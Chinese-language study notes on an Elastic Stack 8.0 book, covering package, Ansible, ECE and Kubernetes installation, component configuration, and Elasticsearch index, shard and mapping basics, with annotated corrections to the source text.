###### Using the Debian package — 选项 1：APT repository（p29）

```bash
# 1. 导入 Elasticsearch PGP key（用于校验从 APT 仓库下载的包）
wget -qO - https://artifacts.elastic.co/GPG-KEY-elasticsearch | sudo apt-key add -

# 2. 安装 apt-transport-https，以便用安全 TLS 连接下载 Debian 包
sudo apt-get install apt-transport-https

# 3. 把 Elastic APT 仓库加入 sources list
echo "deb https://artifacts.elastic.co/packages/8.x/apt stable main" | sudo tee /etc/apt/sources.list.d/elastic-8.x.list

# 4. 安装 Elasticsearch（APT 默认装仓库里最新可用版本）
sudo apt-get update && sudo apt-get install elasticsearch
# 指定版本：
sudo apt-get install elasticsearch=8.0.0

# 5. 安装 Kibana
sudo apt-get install kibana

# 6. 安装 Logstash
sudo apt-get install logstash

# 7. 安装 Beats（<beat> 换成具体 beat 名）
sudo apt-get install <beat>
sudo apt-get install filebeat
sudo apt-get install metricbeat
```

> [!warning] 易错点
> **APT 会自动安装仓库中最新版本的包**。生产环境若不想"悄悄升级"，必须**显式指定版本**，或用 `sudo apt-mark hold elasticsearch` 锁定（解锁用 `sudo apt-mark unhold elasticsearch`）。

###### Using the Debian package — 选项 2：下载 .deb 手动安装（p31）

```bash
# 1-3. 下载 .deb + 校验和，并验证完整性
wget https://artifacts.elastic.co/downloads/elasticsearch/elasticsearch-8.0.0-amd64.deb
wget https://artifacts.elastic.co/downloads/elasticsearch/elasticsearch-8.0.0-amd64.deb.sha512
shasum -a 512 -c elasticsearch-8.0.0-amd64.deb.sha512

# 4. 安装 Elasticsearch
sudo dpkg -i elasticsearch-8.0.0-amd64.deb

# 5-6. Kibana
wget https://artifacts.elastic.co/downloads/kibana/kibana-8.0.0-amd64.deb
sudo dpkg -i kibana-8.0.0-amd64.deb

# 7-8. Logstash
wget https://artifacts.elastic.co/downloads/logstash/logstash-8.0.0-amd64.deb
sudo dpkg -i logstash-8.0.0-amd64.deb

# 9-10. Beats
wget https://artifacts.elastic.co/downloads/beats/<beat>/<beat>-8.0.0-amd64.deb
wget https://artifacts.elastic.co/downloads/beats/filebeat/filebeat-8.0.0-amd64.deb
sudo dpkg -i <beat-name>-<version>-amd64.deb
sudo dpkg -i filebeat-8.0.0-amd64.deb
```

###### Using the RPM package — 选项 1：RPM repository（p32）

```bash
# 1. 导入 PGP key
sudo rpm --import https://artifacts.elastic.co/GPG-KEY-elasticsearch
```

在 `/etc/yum.repos.d/` 下创建 `elasticsearch.repo`：

```ini
[elasticsearch]
name=Elasticsearch repository for 8.x packages
baseurl=https://artifacts.elastic.co/packages/8.x/yum
gpgcheck=1
gpgkey=https://artifacts.elastic.co/GPG-KEY-elasticsearch
enabled=0
autorefresh=1
type=rpm-md
```

```bash
# 3. 安装（默认最新；注意 repository 默认 enabled=0，需 --enablerepo）
sudo yum install --enablerepo=elasticsearch elasticsearch
sudo yum install --enablerepo=elasticsearch elasticsearch-8.0.0

# 4-6. Kibana / Logstash / Beats
sudo yum install kibana
sudo yum install logstash
sudo yum install <beat-name>
sudo yum install filebeat
```

###### Using the RPM package — 选项 2：下载 .rpm 手动安装（p34）

```bash
wget https://artifacts.elastic.co/downloads/elasticsearch/elasticsearch-8.0.0-x86_64.rpm
wget https://artifacts.elastic.co/downloads/elasticsearch/elasticsearch-8.0.0-x86_64.rpm.sha512
shasum -a 512 -c elasticsearch-8.0.0-x86_64.rpm.sha512
sudo rpm --install elasticsearch-8.0.0-x86_64.rpm

wget https://artifacts.elastic.co/downloads/kibana/kibana-8.0.0-x86_64.rpm
sudo rpm --install kibana-8.0.0-x86_64.rpm

wget https://artifacts.elastic.co/downloads/logstash/logstash-8.0.0-x86_64.rpm
sudo rpm --install logstash-8.0.0-x86_64.rpm

wget https://artifacts.elastic.co/downloads/beats/<beat-name>/<beat-name>-8.0.0-x86_64.rpm
wget https://artifacts.elastic.co/downloads/beats/filebeat/filebeat-8.0.0-x86_64.rpm
sudo rpm --install <beat-name>-8.0.0-x86_64.rpm
sudo rpm --install filebeat-8.0.0-x86_64.rpm
```

**锁定版本（RPM 侧）**：

```bash
yum -y install yum-versionlock
yum versionlock add elasticsearch        # 锁定
yum versionlock remove elasticsearch     # 计划升级时解除
```

###### Using systemd to run Elasticsearch（p35）

```bash
systemctl daemon-reload
systemctl enable elasticsearch
systemctl start elasticsearch
systemctl stop  elasticsearch

# 其他组件同理，如 Kibana：
systemctl enable kibana
systemctl start  kibana
```

> [!note] systemd 的主要收益
> 能在 **OS 启动时自动拉起进程**。

###### Confirming Elasticsearch is running（p36）

```bash
curl localhost:9200
```

```json
{
   "name":"test",
   "cluster_name":"elasticsearch",
   "cluster_uuid":"D9HthzrVRTS4yKgSNEfrjg",
   "version":{
      "number":"8.0.0",
      "build_flavor":"default",
      "build_type":"deb",
      "build_hash":"51e9d6f22758d0374a0f3f5c6e8f3a7997850f96",
      "build_date":"2020-11-09T21:30:33.964949Z",
      "build_snapshot":false,
      "lucene_version":"8.7.0",
      "minimum_wire_compatibility_version":"6.8.0",
      "minimum_index_compatibility_version":"6.0.0-beta1"
   },
   "tagline":"You Know, for Search"
}
```

> [!warning] 原文矛盾（p36-37）
> 输出里 `"number"` 标为 **8.0.0**，但 `build_date` 是 **2020-11-09**、`lucene_version` 是 **8.7.0**、hash 为 `51e9d6f22758d0374a0f3f5c6e8f3a7997850f96` —— 这组值实际属于 **7.10.x**（8.0.0 的 Lucene 应为 9.x）。**原书此处是直接复用了 7.10 的响应示例，与标注的版本号自相矛盾**。

**集群健康检查**（确认 green 且无未分配分片）：

```bash
curl localhost:9200/_cluster/health
```

```json
{
   "cluster_name":"elasticsearch",
   "status":"green",
   "timed_out":false,
   "number_of_nodes":1,
   "number_of_data_nodes":1,
   "active_primary_shards":0,
   "active_shards":0,
   "relocating_shards":0,
   "initializing_shards":0,
   "unassigned_shards":0,
   "delayed_unassigned_shards":0,
   "number_of_pending_tasks":0,
   "number_of_in_flight_fetch":0,
   "task_max_waiting_in_queue_millis":0,
   "active_shards_percent_as_number":100.0
}
```

###### Confirming Kibana is running（p38）

浏览器打开 `http://localhost:5601`。

> [!info] 建议复习原书图表：第 38 页 - 图 2.1 Standalone Kibana instance running
> 核心结论：Kibana 首页的**解决方案入口卡片**就是判断"这个集群准备用来做什么"的第一眼线索；standalone 安装默认 **5601** 端口、ES 默认 **9200**。

###### Configuring the components（p38）

所有 Elastic Stack 组件的主配置文件均为 **YAML 格式**。

###### Configuring Elasticsearch（p39）

**JVM 设置**（`/etc/elasticsearch/jvm.options`）：ES 跑在 JVM 上，绝大多数 JVM 设置很少需要改，但**生产集群几乎总要设置 heap size**。

> [!note] Heap 配置两条黄金规则（p39，必背）
> 1. **`-Xms` 与 `-Xmx` 设成相同值** —— 避免节点运行期间发生**资源密集的内存分配过程**（堆扩缩容）。
> 2. **JVM heap 不超过节点可用内存的一半** —— 剩余内存留给 **操作系统与文件系统缓存**（Lucene 严重依赖 page cache）。
>    → 例：**8 GB RAM 的节点 → heap 配 4 GB**。

```bash
# /etc/elasticsearch/jvm.options
-Xms4g  # Minimum heap size
-Xmx4g  # Maximum heap size
```

**节点设置**（`/etc/elasticsearch/elasticsearch.yml`）。单节点集群不改动配置也能启动，但**要组建集群必须配以下项**：

```yaml
# 集群中所有节点应同名
cluster.name: lab-cluster
# 未定义时设为 hostname
node.name: node-a
# 节点 HTTP 监听端口
http.port: 9200
# 节点 TCP 通信端口
transport.tcp.port: 9300
# 数据目录文件系统路径
path.data: /mnt/disk/data
# 日志目录文件系统路径
path.logs: /mnt/disk/logs
# 初始 master 候选节点列表
cluster.initial_master_nodes:
# 集群中其他节点列表
discovery.seed_hosts:
# 服务器监听的 network host
network.host: 0.0.0.0
```

> [!warning] 易错点
> 1. `path.data` / `path.logs` 必须指向**主机上已存在**且 **ES 进程有读写权限**的目录。
> 2. 原书用的 `transport.tcp.port` 是**旧写法**，ES 8 中对应设置为 **`transport.port`**（`transport.tcp.port` 已被移除）。
> 3. `cluster.initial_master_nodes` 只在**集群首次启动（bootstrap）时**需要，之后应移除，否则重启会报错。

**动态设置**用 `_cluster/settings` API 而非改 yml（可在 Kibana Dev Tools 执行）。例：允许 ES 自动创建以 `logs` 开头的索引：

```json
PUT _cluster/settings
{
  "persistent": {
    "action.auto_create_index": "logs*"
  }
}
```

完整设置清单：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/settings.html`

###### Configuring Kibana（p40）

```yaml
# Kibana webserver 监听端口
server.port: 5601
# Kibana 绑定的地址/网卡
server.host: 0.0.0.0
# Kibana 要连接的 Elasticsearch 节点列表。
# 多节点时这里应包含多于 1 个节点（理想情况下是 data node）
elasticsearch.hosts: ["http://elasticsearch1.host:9200", "http://elasticsearch2.host:9200"]
# 若配置了安全，Kibana 连接 ES 用的凭据
elasticsearch.username: "kibana_system"
elasticsearch.password: "kibana_password"
```

完整设置清单：`https://www.elastic.co/guide/en/kibana/8.0/settings.html`

> [!note] Beats 与 Logstash 的配置高度依赖所采集/处理的数据，放在第 6、7 章展开。

###### Summary of configuration file locations（p41）

> [!info] 建议复习原书图表：第 41-42 页 - 表 2.1 Overview of configuration file locations
> 核心结论：配置文件路径按组件固定（Debian/RPM 包安装下 `/etc/elasticsearch/elasticsearch.yml`、`/etc/kibana/kibana.yml`、`/etc/logstash/…`、`/etc/<beat>/<beat>.yml`）；**排查"改了配置没生效"时第一步就是确认改的是不是这个文件**。
> 原书表格的具体单元格内容在语料中缺失（表格未抽取出文本），此处仅保留结论。

> [!note] 可选：用 tar 包运行（p42）
> 也可以不用包管理器、直接跑 tar 归档。这在**开发与测试时很有用**，但**生产环境不推荐**。

#### 2.3 Automating the installation（p42）

**用 Ansible/Puppet 这类配置管理工具自动化的 6 个收益**：

1. **部署快**，尤其大集群
2. **降低节点误配置风险**
3. 自动化配置可**纳入源码管理并集成进 CI/CD**
4. 可**周期性幂等运行**，把任何手工改动回滚掉
5. 组件**易于复制到其他环境**（dev → staging → prod）
6. 可作**灾备策略**的一部分：灾难时在备用 region/机房**快速重建**集群与组件

##### 2.3.1 Using Ansible for automation（p42）

Ansible 是流行的开源配置管理工具，主要用于 Unix 环境，**通过 SSH 工作，目标主机上无需部署 agent**。

###### Important Ansible concepts（p43）

| 概念 | 定义 |
|---|---|
| **Control node** | 运行 Ansible 的主机，通过 SSH 连接 "managed nodes" 执行自动化任务 |
| **Managed node** | 被 control node 管理的主机，通常跑你的 workload（如 ES） |
| **Task** | 可在 managed node 上执行的**单个** Ansible 动作（如"拷贝一个文件过去"就是一个 task） |
| **Inventory** | managed node 的清单；可用标签**分组**，以便只对子集跑任务 |
| **Playbook** | **有序的 task 列表**，可对一组主机以一致、可重复的方式运行 |
| **Role** | 结构化与共享自动化代码的便利方式；一个 role 通常聚焦**单一目标**（如安装 ES），把相关的 task / variables / files / templates 归拢 |

###### Pre-requisites for Ansible deployments（p43）

本章用 Ansible 安装配置**三节点 ES 集群**：

1. 供应基础设施 —— 用你偏好的云厂商开三台计算实例（规格见原书 **表 2.2**）。也可用 **Terraform** 之类以声明式 IaC 方式跨云供应。
2. 在本机装 Ansible（`https://docs.ansible.com/ansible/latest/installation_guide/intro_installation.html`），确保能用**公钥认证 SSH** 到 managed nodes，并在 control host 上装好：
   - **git** —— 从 GitHub 克隆 Ansible role
   - **curl** —— 调 ES REST API
   - **jq** —— 处理与格式化 JSON 响应

###### Running the Ansible playbook（p44）

```bash
# 1. 建 playbook 目录并克隆 elastic 官方 ansible-elasticsearch role
mkdir elasticsearch-playbook && cd elasticsearch-playbook
mkdir -p roles/ansible-elasticsearch
git clone https://github.com/elastic/ansible-elasticsearch.git roles/ansible-elasticsearch

# 2. 建 inventory 文件
touch test_inventory
```

`test_inventory`：

```ini
[node1]
35.244.101.47
[node2]
35.244.118.143
[node3]
35.189.50.32
[elasticsearch:children]
node1
node2
node3
```

`playbook.yml`：

```yaml
- name: Bootstrap node
  hosts: node1
  roles:
    - role: ansible-elasticsearch
  vars:
    es_config:
      cluster.name: "test-cluster"
      cluster.initial_master_nodes: ["35.244.101.47", "35.244.118.143", "35.189.50.32"]
      discovery.seed_hosts: ["35.244.101.47:9300", "35.244.118.143:9300", "35.189.50.32:9300"]
      es_heap_size: 4g
- name: Node 2 and 3
  hosts: [node2, node3]
  roles:
    - role: ansible-elasticsearch
  vars:
    es_config:
      cluster.name: "test-cluster"
      cluster.initial_master_nodes: ["35.244.101.47", "35.244.118.143", "35.189.50.32"]
      discovery.seed_hosts: ["35.244.101.47:9300", "35.244.118.143:9300", "35.189.50.32:9300"]
      es_heap_size: 4g
```

```bash
# 6. 运行 playbook
ansible-playbook -i test_inventory playbook.yml

# 7. 验证（node1-ip 换成节点 1 的 IP）
curl http://node1-ip:9200/
curl http://node1-ip:9200/_cluster/health
curl http://node1-ip:9200/_cat/nodes
```

> [!warning] 易错点（原书强调）
> YAML 的**空格与缩进就是语法**；缩进错误会直接报错。仓库里有缩进正确的版本。
> 另外注意原书代码块里 `es_heap_size: 4g` 的缩进位置在 PDF 排版中显得偏右，实际应与 `cluster.name` 同级（同属 `es_config`）。

> [!info] 建议复习原书图表：第 46 页 - 图 2.2 Successful completion of the Ansible playbook；第 47 页 - 图 2.3 Elasticsearch running and displaying cluster health
> 核心结论：playbook 跑完后用 **`_cat/nodes`** 能看到 3 个节点、且其中有 master 列标记 `*` 的节点 —— 这才是"集群真正形成"的证据，光看 9200 端口通不代表集群成立。

> [!note] 本书只讲 ES 的 Ansible role；**Kibana、Logstash、Beats 的 role 由社区提供**，可在线找到。

##### 2.3.2 Using Elastic Cloud Enterprise (ECE) for orchestration（p48）

**为什么需要编排**：手动管理大集群工作量大；**扩缩容、版本升级**都要管理员在敏感环境里规划执行；若一个团队管多个部署，这种负担会**叠加放大**。

**ECE** 是 Elastic 的**订阅产品**，通过 **API 或 Web 界面**供应与管理 ES 部署。能力包括：

- **滚动升级**：部署配置变更、栈版本升级、扩缩容事件，**无需人工干预**
- 支持 **multi-zone** 设置，为部署提供高可用

###### ECE architecture（p48）

ECE 用 **Docker** 把平台服务跑成虚拟化组件，依赖以下三类组件：

| 组件 | 职责 |
|---|---|
| **Control plane（控制面）** | ① 管理 **allocator 节点**的内存使用与容量；② 存储并管理 allocator 与平台上 ES 部署的**路由与代理配置**；③ 作为部署**配置与状态的唯一真相来源（single source of truth）**；④ 提供 **cloud UI 与 ECE API**；⑤ 监听 API 新请求并执行；⑥ **把 ES 集群节点分配到 allocator**，在**强制可用区合规**的同时最大化资源利用率 |
| **Allocators** | 运行 ES 与 Kibana 实例的主机（**跑在 Docker 容器里**）。扩容=加 allocator。allocator 通常应有**足够内存跑多个 ES 实例**。此外还负责：① 按 control plane 要求**创建/重启/终止实例容器**；② **向 control plane 上报内存容量**以最大化利用率 |
| **Proxies** | 由于 ES/Kibana 部署可跨多个 allocator，**proxy 是任何摄入/搜索客户端与用户的 ingress 入口**。职责：① 用请求中的 **deployment ID** 路由到正确实例（UUID/容器映射存在 control plane，但**由 proxy 缓存**，以减轻 control plane 停机对业务的影响）；② 对**可用区做健康检查**，把请求从不健康 zone 路由开；③ 通过"**仅在分片迁移完成后才把请求路由到新 ES 节点**"实现**零停机滚动升级** |

###### ECE installation size（p49）

| 规模 | 主机数 | 布局 |
|---|---|---|
| **Small** | **3** | 每台主机同时跑 **control plane + proxy + allocator** 三个角色 |
| **Medium** | **6** | 3 台跑 **control plane + proxy**，另外 3 台跑 **allocator**；可再加 allocator 增容量 |
| **Large** | **≥9** | 3 台 **control plane** + 3 台 **proxy** + 3 台或更多 **allocator** |

> [!note] 为什么 control plane 要 3 台
> **3 台才能形成 quorum**：单节点故障后**剩下 2 台仍能达成法定人数继续工作**。规模越大，各组件拆到独立主机 → **主机故障时韧性更好、每个组件可用资源更多**。
> 硬件建议：`https://www.elastic.co/guide/en/cloud-enterprise/current/ece-hardware-prereq.html`

> [!info] 建议复习原书图表：第 50 页 - 图 2.4 ECE component architecture
> 核心结论：**客户端 → Proxy →（按 deployment ID 路由）→ Allocator 上的 ES/Kibana 容器**，而 **Control plane 只管元数据与调度、不在数据路径上** —— 这正是 proxy 缓存映射后"control plane 短暂不可用也不影响业务"的原因。

###### Installing ECE（p50）

前置条件：

- 供应 **3 台**计算实例/虚拟机，**每台至少 4 vCPU + 8 GB RAM**
- 本机装好 **Ansible**
- 安装 **ecctl** 命令行工具：`https://github.com/elastic/ecctl`

代码在 `Chapter2/ece-playbook`。

```bash
# 1. 建目录并克隆 role
mkdir ece-playbook && cd ece-playbook
mkdir -p roles/ansible-ece
git clone https://github.com/elastic/ansible-elastic-cloud-enterprise.git roles/ansible-ece
touch test_inventory
touch playbook.yml
```

`test_inventory`：

```ini
[primary]
host1-ip
[secondary]
host2-ip
[tertiary]
host3-ip
[ece:children]
primary
secondary
tertiary
```

`playbook.yml`：

```yaml
---
- hosts: primary
  become: yes
  gather_facts: true
  roles:
    - ansible-ece
  vars:
    ece_primary: true
    elastic_authorized_keys_file: "<path_to_ssh_key>"
    availability_zone: "zone-1"
- hosts: secondary
  become: yes
  gather_facts: true
  roles:
    - ansible-ece
  vars:
    ece_roles: [director, coordinator, proxy, allocator]
    elastic_authorized_keys_file: "<path_to_ssh_key>"
    availability_zone: "zone-2"
- hosts: tertiary
  become: yes
  gather_facts: true
  roles:
    - ansible-ece
  vars:
    ece_roles: [director, coordinator, proxy, allocator]
    elastic_authorized_keys_file: "<path_to_ssh_key>"
    availability_zone: "zone-3"
```

```bash
# 4. 运行 playbook（--skip-tags setup_filesystem：本例用主机 root 文件系统，跳过建文件系统任务）
ansible-playbook -i test_inventory playbook.yml --skip-tags setup_filesystem
```

```bash
# 5. 验证：ECE admin console 地址
https://<your-host-ip>:12443
```

> [!warning] 原文笔误（p52-53）
> 原书 secondary 与 tertiary 两段的 `elastic_authorized_keys_file:` 在 PDF 排版中出现**重复写法**（`elastic_authorized_keys_file:     elastic_authorized_keys_file: "..."`）—— 这是排版重复，**实际只需一个键**。
> 另外命令行标志在书中被印成单破折号形式（`–skip-tags`），实际执行应使用双破折号 `--skip-tags`。

> [!info] 建议复习原书图表：第 53 页 - 图 2.5 Ansible playbook 安装 ECE 成功；图 2.6 ECE 首页显示当前部署；第 54 页 - 图 2.7 ECE platform summary page
> 核心结论：全新安装的 ECE 上已经存在若干 **system deployments**（平台自用）；platform summary 页能看到**实例数、所在 zone、角色**——这是验证"3 zone 高可用"是否装对的唯一入口。

###### Creating your deployment on ECE（p54）

**一个 deployment = 一个 ES 集群（含 1 个或多个节点）+ 一个或多个连接到该集群的 Kibana 实例**。创建时可：

1. 选择**预配置模板**（**Security / Enterprise Search / Observability**），若没有特定用例则选 **Elastic Stack**（通用部署）
2. 选择 ES 节点是否需要**自定义硬件 profile**（如 **hot/warm 节点**）——见第 13 章
3. 选择 **Elastic Stack 版本**
4. 配置**部署监控设置**
5. 配置**部署安全设置**

> [!note] 部署后的账号
> ECE 会创建一个 **`elastic` 用户账号及密码**（可从 UI 下载），该账号在集群上**拥有管理员权限**。
> **ECE 可自动把当前 ECE 管理员用户认证进 Kibana**；非 ECE 用户访问 ES 部署则用 **Kibana 上创建的用户名/密码**认证。

###### Creating deployments programmatically（p57）

```bash
# 1. 初始化 ecctl（按提示输入 ECE admin console 的用户名与密码）
ecctl init --insecure
# --insecure 用于临时关闭对 ECE API 主机的 SSL 校验；生产应配置受信 SSL 证书

# 2. 用文件创建部署（deployment.json 在本章代码仓库）
ecctl deployment create --file ecctl/deployment.json

# 3. 列出运行中的部署
ecctl deployment list
```

> [!note] ecctl 的价值
> 集群配置可**存在版本控制的文件里**，从而纳入自动化工具链。

##### 2.3.3 Running on Kubernetes（p59）

- **ECK（Elastic Cloud on Kubernetes）** 是一个 **Kubernetes operator**，支持 **Elasticsearch、Kibana、Beats** 的编排；也能**无停机**地处理滚动升级与配置变更。
- 适合**已有 workload 跑在 K8s** 的团队，在同一平台上管理多个 ES 部署。
- Kubernetes 用**声明式配置**管理容器化 workload。

> [!warning] ECK 是**付费订阅特性**（p59 Note，原书明确标注）。

```bash
# 1. 安装 ECK Kubernetes operator（本书用 1.9.1）
kubectl create -f https://download.elastic.co/downloads/eck/1.9.1/crds.yaml
```

```bash
kubectl apply -f https://download.elastic.co/downloads/eck/1.9.1/operator.yaml

# 2. 创建一个统一的三节点 ES 集群
cat <<EOF | kubectl apply -f -
apiVersion: elasticsearch.k8s.elastic.co/v1
kind: Elasticsearch
metadata:
  name: my-cluster
spec:
  version: 8.0.0
  nodeSets:
  - name: default
    count: 3
    config:
      node.store.allow_mmap: false
EOF

# 3a. 取 elastic 用户密码
PASSWORD=$(kubectl get secret my-cluster-es-elastic-user -o go-template='{{.data.elastic | base64decode}}')
echo $PASSWORD

# 3b. 端口转发（另开一个终端）
kubectl port-forward service/my-cluster-es-http 9200

# 3c. 访问 ES（-k 跳过证书校验，ECK 默认开启 TLS）
curl -u "elastic:$PASSWORD" -k https://localhost:9200
```

```bash
# 4. 部署 Kibana
cat <<EOF | kubectl apply -f -
apiVersion: kibana.k8s.elastic.co/v1
kind: Kibana
metadata:
  name: my-cluster
spec:
  version: 8.0.0
  count: 1
  elasticsearchRef:
    name: my-cluster
EOF

# 5. 检查 Kibana 状态
kubectl get kibana

# 6a. 端口转发
kubectl port-forward service/my-cluster-kb-http 5601
# 6b. 浏览器打开 https://localhost:5601，用 elastic + 3a 得到的密码登录
```

在 Kibana 左侧导航 **Management → Dev Tools** 里可查看底层集群：

```json
GET _cluster/health
GET _cat/nodes
```

> [!info] 建议复习原书图表：第 61 页 - 图 2.13 New Pods running Elasticsearch nodes；第 61 页 - 图 2.14 Elasticsearch running on Kubernetes；第 62 页 - 图 2.15 Kibana instance running on Kubernetes；第 63 页 - 图 2.16 集群状态与节点
> 核心结论：ECK 下 **ES/Kibana 都以 Pod 形式存在，默认启用 TLS 与 `elastic` 用户**，所以本地访问必须 `port-forward` + `-k`（或配可信证书）；`node.store.allow_mmap: false` 是因为容器里 mmap 常受限。

#### 2.4 Configuration of your lab environment（p63）

后续章节的默认实验环境**至少**应包含：

| 组件 | 要求 |
|---|---|
| Elasticsearch | **单节点集群**，heap **至少 500 MB** |
| Kibana | **1 个实例**，连到该 ES 集群 |
| Logstash | **1 个实例** |
| Beats | 具备**按需安装运行**的能力 |

- 为方便起见，可以**全部跑在本地机器**上；各组件的归档包可随时下载运行。
- 书中练习**默认你已启动 ES 与 Kibana**；Logstash/Beats 的启动说明会在需要时给出。
- 也可以用**云上托管部署**（Elastic Cloud 提供免费试用）。

#### 2.5 Summary（p64）

> [!question] 第 2 章自测
> 1. 用包管理器安装的 3 个最佳实践好处是什么？
> 2. `-Xms` / `-Xmx` 为什么要设成相同值？heap 为什么不超过物理内存一半？8 GB 机器配多少？
> 3. `elasticsearch.yml` 里组建集群必须的 8 个配置项分别是什么？
> 4. `kibana.yml` 里 `elasticsearch.hosts` 多节点时应该填什么类型的节点？
> 5. Ansible 的 control node / managed node / inventory / playbook / role 分别是什么？
> 6. ECE 的 control plane / allocator / proxy 各自职责？proxy 缓存 UUID 映射的意义？
> 7. ECE small / medium / large 分别几台主机、怎么分布？为什么 control plane 要 3 台？
> 8. ESS / ECE / ECK 的形态区别？哪个是付费特性？
> 9. 实验环境的最小配置是什么？
> 10. 锁定包版本：Debian 系和 RPM 系分别用什么命令？

---

## Section 2：使用 Elastic Stack（p86）

> [!abstract] 本篇主线（p86）
> 逐个组件深入：第 3-5 章 **Elasticsearch**（索引/搜索 → 聚合/生命周期/管道/告警 → 机器学习），第 6 章 **Beats**，第 7 章 **Logstash**，第 8 章 **Kibana**，第 9 章 Elastic Agent/Fleet。

---

### 第 3 章 Indexing and Searching for Data（p67）

> [!abstract] 本章主线
> 四个主题：**索引内部机制**（分片/文档/字段/mapping/数据类型/模板）→ **节点角色** → **集群形成** → **搜索（Query DSL）**。
> 本章是全书的**地基**：第 4 章的聚合、第 10 章的全文检索、第 13 章的分层架构都建立在这些概念上。

> [!tip] 本章覆盖（p67）
> - Understanding the internals of an Elasticsearch index
> - Index mappings、支持的数据类型与 settings
> - Elasticsearch node types
> - Searching for data

#### 3.1 Technical requirements（p68）

| 项目 | 内容 |
|---|---|
| 代码 | `https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0/tree/main/Chapter3` |
| 环境 | 本地启动 ES + Kibana（或用第 2 章的任意方式） |
| 工具 | 推荐用 **Kibana Dev Tools**（在 Kibana 左侧导航 **Management** 区）；也可直接用 `curl` / Postman |

> [!note] 为什么用 Dev Tools
> Dev Tools 帮你处理掉 **authentication、content headers、hostnames** 等样板，让你专注写 API 调用。

> [!info] 建议复习原书图表：第 68 页 - 图 3.1 Kibana Dev Tools console
> 核心结论：Dev Tools 左侧写请求、右侧显示响应，**一次可放多个请求并分别执行**——这是本书后续所有 `GET/POST/PUT` 示例的默认执行环境。

#### 3.2 Understanding the internals of an Elasticsearch index（p69）

**索引（index）是什么**：存储和**组织相关文档**的地方。文档不必都是同一类型，但一般是相关的。
**SQL 类比**：一个 index ≈ 一个**包含多张表的 database**（每张表设计用于单一类型数据）。

**分片机制**（必背）：

- 索引由**主分片（primary shards）**组成；主分片可被复制为**副本分片（replica shards）**以实现高可用。
- **每个分片都是一个 Lucene index 实例**，能处理索引与搜索请求。
- **主分片可处理读和写**；**副本分片只读**。
- 文档写入时**先由主分片索引，再复制到副本分片**；**只有副本成功更新后，索引请求才被确认（acknowledged）** → 保证**跨集群的读一致性**。
- **主副分片始终分配在不同节点**上，提供冗余与可扩展性。
- 若持有主分片的节点丢失 → 对应**副本被提升为新主** → 再从新主**拷贝数据到另一个节点**生成新副本。
- **副本分片可独立于主分片响应搜索（读）请求**；因主副分布在不同节点（为索引提供更多计算资源），**加副本 = 提升读扩展性**。
- 索引可由**多个主分片**组成，每个主分片都能写入；ES 会**尽量把分片均匀分布到集群**，因此**加主分片 = 提升写扩展性**。

> [!note] 分片总数怎么算（p69 Note，必背）
> **副本是按每个主分片分配的**：
> - 2 主 + 1 副 → **4 个分片**（每个主各 1 个副本）
> - 2 主 + 2 副 → **6 个分片**

> [!warning] 易错点
> "1 个副本" 不是"整个索引 1 份副本"，而是"**每个主分片各 1 份**"。这是算分片数、算磁盘占用时最常见的错误。

**创建索引**：

```json
// 用默认主分片数(1)和副本数(1)创建
PUT my-index

// 查看索引
GET my-index

// 查看集群上所有索引
GET _cat/indices

// 自定义：3 主 1 副
PUT my-other-index
{
  "settings": {
    "index": {
      "number_of_shards": 3,
      "number_of_replicas": 1
    }
  }
}
```

> [!note] 分片大小经验值（p70，必背）
> 为最大化索引/搜索性能，分片应**尽量均匀分布到各节点**。
> **每个分片应持有 30 GB ~ 50 GB 数据**（取决于数据类型与使用方式）：
> - **高性能搜索**用例 → 受益于**更小的分片**，跑更快的搜索与聚合
> - **日志**用例 → 适合**稍大的分片**，在集群里存更多数据
>
> 分片大小与每节点分片数可按性能需求、硬件、用例调整。

##### 3.2.1 Inside an index（p71）

###### 文档与系统字段

- ES 文档是存储在索引里的 **JSON 对象**；**SQL 类比：一行记录**。
- JSON 文档是复杂数据结构，含 key/value 对；**key 一般是字符串**，**value 可以是嵌套对象、数组，或 datetime、geo_point、IP 地址等数据类型**。
- 文档被索引后存于 **`_source` 字段**。此外每个文档还有两个系统字段：
  - **`_index`** —— 文档所在索引名
  - **`_id`** —— 索引内唯一的文档标识符

> [!note] `_type` 的消亡史（p71）
> 旧版 ES 有 **`_type`** 字段表示文档类型（便于按类型过滤搜索）。该字段在 **ES 7.0 被弃用**，并将在未来移除；弃用后 `_type` 的值固定为 **`_doc`**。
> 这也是为什么所有写入 API 的路径都是 `<index>/_doc/<id>`。

###### Index settings（p71）

- 索引属性与功能参数由 **index settings** 定义。
- 设置分两类：**static**（索引创建后**不可改**）与 **dynamic**（**随时可改**）。
- 完整清单：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/index-modules.html`

###### Fields in a document（p71）

文档中的字段（key/value 对）**SQL 类比：表中的一列**。

###### 两种写入方式（p72）

```json
// 方式一：显式指定 _id
PUT my-index/_doc/1
{
  "year": 2021,
  "city": "Melbourne",
  "country": "Australia",
  "population_M": 4.936
}

PUT my-index/_doc/2
{
  "year": 2021,
  "city": "Sydney",
  "country": "Australia",
  "population_M": 5.23
}
```

```json
// 方式二：自动生成 _id（用 POST，不指定 id）
POST my-index/_doc/
{
  "year": "2021",
  "city": "Brisbane",
  "country": "Australia",
  "population_M": 2.28
}

POST my-index/_doc/
{
  "year": "2021",
  "city": "Canberra",
  "country": "Australia",
  "population_M": 0.395
}
```

```json
// 取出索引中所有文档
GET my-index/_search
```

> [!note] 性能考点（p75 Note，必背）
> **自动生成 ID 更高效、索引性能更好**。
> 原因：用**显式 `_id`** 时，ES 在写入前**必须先检查主分片上是否已存在同一 `_id` 的文档**；而**自动生成 ID** 用的是**基于时间的 UUID**，**根本不需要做这个检查**，因此更快。

> [!info] 建议复习原书图表：第 73 页 - 图 3.2 Search results from my-index；第 75 页 - 图 3.3 Difference between manually and automatically generated IDs
> 核心结论：`PUT .../_doc/<id>` 与 `POST .../_doc/` 的差别不只是 HTTP 动词，而是**是否触发"存在性检查"**——这是高吞吐写入场景（日志）默认用自动 ID 的原因。

###### Index mappings（p76）

- 文档中**所有字段都需要映射到某个数据类型**。mapping 指定每个字段的类型，并决定该字段**如何被索引与分析（analyzed）以供搜索**。
- **SQL 类比：建表时定义的 schema**。
- mapping 可**显式声明**或**动态生成**。

**动态映射（dynamic mapping）**：

- 为了好上手，ES 可以自动动态创建 mapping：新字段出现时，ES **看该字段的值来猜类型**。
- **一旦某字段在某索引中被映射，就不能再改**。
- 后续文档若含**冲突的字段值**（比如该是整数却来了字符串），**索引请求不会成功**。

